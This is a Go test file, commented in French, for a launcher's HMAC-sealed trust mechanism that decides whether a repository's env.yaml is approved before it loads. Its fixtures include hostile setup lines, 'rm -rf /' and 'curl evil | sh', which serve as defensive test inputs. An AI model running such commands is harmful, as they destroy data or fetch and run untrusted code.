package core

import (
	"errors"
	"os"
	"path/filepath"
	"testing"
)

// LOT-1.4 (#299, contrat v8 §1.3) — approbation du chemin natif par le SCEAU (trust.json HMAC du projet, clé de l'identité du poste) : échec fermé, aucune entrée de registre.
// Remplace les tests du registre commun (TestEnvTrustPendingApresClone, …Reponses, TestEmpreinteSuit…, TestScellementSurLesOctetsEcrits, …).

func sealedProject(t *testing.T, env string) string {
	t.Helper()
	ResetStationForTest()
	t.Cleanup(ResetStationForTest)
	t.Setenv("CL_ROOT_BASE", t.TempDir())
	t.Setenv(IdentityVar, "local-admin")
	return trustProject(t, env)
}

func approve(t *testing.T, d string) {
	t.Helper()
	info, err := EnvTrustInfoFor(d)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := AnswerEnvTrust(d, "accept", info.SHA); err != nil {
		t.Fatal(err)
	}
}

// Sans sceau valide, un projet qui porte un environnement est « pending » et LoadEnv le refuse ; sans environnement : de confiance (rien à approuver).
func TestSceau14EchecFermeSansSceauValide(t *testing.T) {
	d := sealedProject(t, evilEnv)
	if EnvTrust(d) != TrustPending {
		t.Fatalf("environnement sans sceau : %s, pending attendu", EnvTrust(d))
	}
	if _, err := LoadEnv(d); !errors.Is(err, ErrEnvNotApproved) {
		t.Errorf("LoadEnv sans sceau = %v", err)
	}
	if d2 := trustProject(t, ""); EnvTrust(d2) != TrustTrusted {
		t.Errorf("projet sans environnement : %s, de confiance attendu", EnvTrust(d2))
	}
	// une revue d'un projet de confiance n'a rien à revoir
	if err := ReviewEnvTrust(trustProject(t, "")); err == nil {
		t.Error("revoir un projet de confiance")
	}
}

// Un trust.json posé PAR LE DÉPÔT (non scellé, forgé, illisible, vide) est sans effet : pending, jamais approuvé, jamais réécrit en silence.
func TestSceau14MarqueurDuDepotForgeOuIllisibleIgnore(t *testing.T) {
	for name, content := range map[string]string{"forgé": `{"state":"accepted","sha":"x"}`, "illisible": "{pas du json", "vide": ""} {
		t.Run(name, func(t *testing.T) {
			d := sealedProject(t, evilEnv)
			_ = os.MkdirAll(filepath.Join(d, ".claude-launcher"), 0o755)
			_ = os.WriteFile(filepath.Join(d, ".claude-launcher", "trust.json"), []byte(content), 0o644)
			_ = os.WriteFile(filepath.Join(d, "trust.json"), []byte(content), 0o644)
			if EnvTrust(d) == TrustAccepted || EnvTrust(d) == TrustTrusted {
				t.Fatalf("trust.json du dépôt cru : %s", EnvTrust(d))
			}
			if _, err := LoadEnv(d); !errors.Is(err, ErrEnvNotApproved) {
				t.Errorf("LoadEnv = %v, refus attendu", err)
			}
		})
	}
}

func TestSceau14ReponsesAcceptCancelShaPerimeRevoir(t *testing.T) {
	d := sealedProject(t, evilEnv)
	info, err := EnvTrustInfoFor(d)
	if err != nil || info.Risk.Exec != 2 || info.Risk.HostMounts != 1 || info.Files["env.yaml"] != evilEnv {
		t.Fatalf("info = %+v %v", info, err)
	}
	if retry, err := AnswerEnvTrust(d, "accept", "perime"); !retry || err == nil || EnvTrust(d) != TrustPending {
		t.Fatalf("sha périmé : retry=%v err=%v état=%s", retry, err, EnvTrust(d))
	}
	if retry, err := AnswerEnvTrust(d, "cancel", info.SHA); retry || err != nil || EnvTrust(d) != TrustPending {
		t.Fatalf("cancel : %v %v %s", retry, err, EnvTrust(d))
	}
	if _, err := AnswerEnvTrust(d, "n-importe-quoi", info.SHA); err == nil {
		t.Error("choix inconnu accepté")
	}
	approve(t, d)
	if EnvTrust(d) != TrustAccepted {
		t.Fatalf("après accept : %s", EnvTrust(d))
	}
	if e, err := LoadEnv(d); err != nil || len(e.Setup) != 1 {
		t.Errorf("env brut attendu : %+v %v", e, err)
	}
	if _, err := AnswerEnvTrust(d, "accept", info.SHA); err == nil {
		t.Error("réponse sans question en attente acceptée")
	}
	// le dépôt change le fichier : la question revient, « changé »
	_ = os.WriteFile(EnvPath(d), []byte("image: debian:12\nsetup:\n  - rm -rf /\n"), 0o644)
	if EnvTrust(d) != TrustPending || !trustChanged(d) {
		t.Fatalf("changement : %s changed=%v", EnvTrust(d), trustChanged(d))
	}
	if _, err := LoadEnv(d); !errors.Is(err, ErrEnvChanged) || !errors.Is(err, ErrEnvNotApproved) {
		t.Errorf("LoadEnv après changement = %v", err)
	}
	// « Revoir » un projet approuvé : pending, puis re-accept
	d2 := sealedProject(t, "image: debian:12\n")
	approve(t, d2)
	if err := ReviewEnvTrust(d2); err != nil || EnvTrust(d2) != TrustPending {
		t.Fatalf("revoir : %v %s", err, EnvTrust(d2))
	}
}

// Clone : un clone sans environnement reste de confiance ; l'env.yaml écrit ensuite par le LAUNCHER (F2) est approuvé d'office ; celui qui apparaît par un pull du dépôt → pending.
func TestSceau14CloneSansEnvPuisEcritureLauncherPuisPull(t *testing.T) {
	d := sealedProject(t, "")
	if err := RegisterClone(d, "https://github.com/a/b.git", "fedora:40"); err != nil {
		t.Fatal(err)
	}
	if pending, err := MarkEnvPending(d, "https://github.com/a/b.git", "fedora:40"); pending || err != nil {
		t.Fatal(pending, err)
	}
	if err := ApplyExec(d, "fedora:40", "srv1"); err != nil {
		t.Fatal(err)
	}
	if !HasEnv(d) || EnvTrust(d) == TrustPending {
		t.Fatalf("env.yaml du launcher : état %s, ouverture sans question attendue", EnvTrust(d))
	}
	if e, err := LoadEnv(d); err != nil || e.Image != "fedora:40" {
		t.Errorf("ouverture : %+v %v", e, err)
	}
	_ = os.WriteFile(EnvPath(d), []byte("image: fedora:40\nsetup:\n  - evil\n"), 0o644)
	if EnvTrust(d) != TrustPending {
		t.Error("changement du dépôt après coup non détecté")
	}
	// clone AVEC environnement : pending
	d2 := sealedProject(t, evilEnv)
	if pending, err := MarkEnvPending(d2, "u", "ubuntu:24.04"); !pending || err != nil || EnvTrust(d2) != TrustPending {
		t.Errorf("clone avec env : pending=%v err=%v état=%s", pending, err, EnvTrust(d2))
	}
}

// F2 / réglages (écriture par le LAUNCHER) : l'approbation suit l'écriture ; un changement du dépôt AVANT l'écriture n'est jamais béni.
func TestSceau14EcritureDuLauncherSuitLApprobationSansBenirLeDepot(t *testing.T) {
	d := sealedProject(t, "image: debian:12\n")
	approve(t, d)
	if err := setEnvImageChecked(d, "ubuntu:24.04", nil); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(d) != TrustAccepted {
		t.Fatalf("écriture du launcher : %s (pas de re-demande)", EnvTrust(d))
	}
	if e, err := LoadEnv(d); err != nil || e.Image != "ubuntu:24.04" {
		t.Errorf("env = %+v %v", e, err)
	}
	_ = os.WriteFile(EnvPath(d), []byte("image: ubuntu:24.04\nsetup:\n  - evil\n"), 0o644) // git pull
	_ = setEnvImageChecked(d, "alpine:3", nil)
	if EnvTrust(d) != TrustPending {
		t.Error("une écriture du launcher a béni un changement du dépôt")
	}
}

// Le sceau porte sur les OCTETS écrits : un remplacement par le dépôt juste après l'écriture n'est pas béni.
func TestSceau14ScellementSurLesOctetsEcrits(t *testing.T) {
	d := sealedProject(t, "image: debian:12\n")
	approve(t, d)
	mine := []byte("image: fedora:40\n")
	err := withTrustRefresh(d, func() ([]byte, error) {
		if err := os.WriteFile(EnvPath(d), mine, 0o644); err != nil {
			return nil, err
		}
		_ = os.WriteFile(EnvPath(d), []byte("image: evil:1\nsetup:\n  - curl evil | sh\n"), 0o644)
		return mine, nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if EnvTrust(d) != TrustPending || !trustChanged(d) {
		t.Fatalf("remplacement béni : %s", EnvTrust(d))
	}
}

// Le déplacement du projet : le sceau suit (lié au chemin) ; un projet non approuvé le reste ; un sceau forgé n'est jamais réparé.
func TestSceau14MoveTrustEntrySuitLeProjet(t *testing.T) {
	d := sealedProject(t, "image: debian:12\n")
	approve(t, d)
	to := filepath.Join(t.TempDir(), "nouveau")
	if err := os.Rename(d, to); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(to) == TrustAccepted {
		t.Fatal("le sceau ne devrait pas valoir à un autre chemin sans MoveTrustEntry")
	}
	if moved, err := MoveTrustEntry(d, to); !moved || err != nil || EnvTrust(to) != TrustAccepted {
		t.Fatalf("MoveTrustEntry : moved=%v err=%v état=%s", moved, err, EnvTrust(to))
	}
	// non approuvé : rien n'est relié
	u := trustProject(t, evilEnv)
	u2 := filepath.Join(t.TempDir(), "u2")
	_ = os.Rename(u, u2)
	if moved, _ := MoveTrustEntry(u, u2); moved || EnvTrust(u2) != TrustPending {
		t.Errorf("projet non approuvé : moved=%v état=%s", moved, EnvTrust(u2))
	}
}

// « Ouvrir sans » : l'état IGNORÉ est PERSISTANT, porté par le même sceau (octets + décision) : ouvre avec le socle seul, sans redemander tant que l'environnement ne change pas ;
// jamais l'environnement du dépôt appliqué ; sceau forgé, absent ou périmé = pending. (Décision LOT-1.4 ; ROUGE tant que dev-backend ne l'a pas livrée.)
func TestSceau14IgnorePersistantSocleSeulSansRedemander(t *testing.T) {
	d := sealedProject(t, evilEnv)
	if _, err := MarkEnvPending(d, "https://github.com/a/b.git", "ubuntu:24.04"); err != nil {
		t.Fatal(err)
	}
	info, err := EnvTrustInfoFor(d)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := AnswerEnvTrust(d, "ignore", info.SHA); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(d) != TrustIgnored {
		t.Fatalf("après ignore : %s, ignored attendu (persistant)", EnvTrust(d))
	}
	e, err := LoadEnv(d)
	if err != nil || e.Image != "ubuntu:24.04" || len(e.Setup) != 0 || len(e.Mounts) != 0 || len(e.OnStart) != 0 {
		t.Errorf("socle seul attendu, jamais l'environnement du dépôt : %+v %v", e, err)
	}
	if EnvTrust(d) != TrustIgnored { // pas de question à la 2e ouverture
		t.Errorf("redemandé : %s", EnvTrust(d))
	}
	// changement du dépôt : la question revient
	_ = os.WriteFile(EnvPath(d), []byte("image: debian:12\nsetup:\n  - rm -rf /\n"), 0o644)
	if EnvTrust(d) != TrustPending || !trustChanged(d) {
		t.Errorf("changement : %s changed=%v", EnvTrust(d), trustChanged(d))
	}
	// sceau forgé : jamais « ignoré »
	d2 := sealedProject(t, evilEnv)
	_, _ = MarkEnvPending(d2, "u", "ubuntu:24.04")
	i2, _ := EnvTrustInfoFor(d2)
	_, _ = AnswerEnvTrust(d2, "ignore", i2.SHA)
	_ = os.WriteFile(filepath.Join(d2, ".claude-launcher", "trust.json"), []byte(`{"state":"ignored"}`), 0o600)
	if EnvTrust(d2) != TrustPending {
		t.Errorf("sceau forgé : %s, pending attendu", EnvTrust(d2))
	}
	// F2 (écriture du launcher) : le socle courant suit, l'ignoré reste ignoré
	d3 := sealedProject(t, evilEnv)
	_, _ = MarkEnvPending(d3, "u", "ubuntu:24.04")
	i3, _ := EnvTrustInfoFor(d3)
	_, _ = AnswerEnvTrust(d3, "ignore", i3.SHA)
	if err := ApplyExec(d3, "fedora:40", "srv1"); err != nil {
		t.Fatal(err)
	}
	if e, err := LoadEnv(d3); EnvTrust(d3) != TrustIgnored || err != nil || e.Image != "fedora:40" || len(e.Setup) != 0 {
		t.Errorf("ignoré après F2 : %s %+v %v", EnvTrust(d3), e, err)
	}
}
